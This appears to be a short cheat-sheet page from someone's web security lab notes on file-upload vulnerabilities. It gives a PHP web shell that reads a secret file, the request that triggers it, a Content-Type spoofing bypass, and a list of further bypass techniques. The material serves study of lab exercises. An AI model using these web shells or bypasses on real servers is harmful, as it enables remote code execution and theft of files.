# File upload

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| RCE via web shell upload | avatar upload | Upload `exploit.php`: `<?php echo file_get_contents('/home/carlos/secret'); ?>`, then `GET /files/avatars/exploit.php` | No validation; PHP executes server-side |
| Content-Type restriction bypass | avatar upload | Same `.php`, but set `Content-Type: image/jpeg` in the multipart part | Server trusts the Content-Type header, not the real content |

## Notes

- After upload, fetch the file back from its served path to trigger execution.
- Bypass ladder: Content-Type → extension blacklist (`.phtml`) → path traversal in filename → polyglot → race condition.
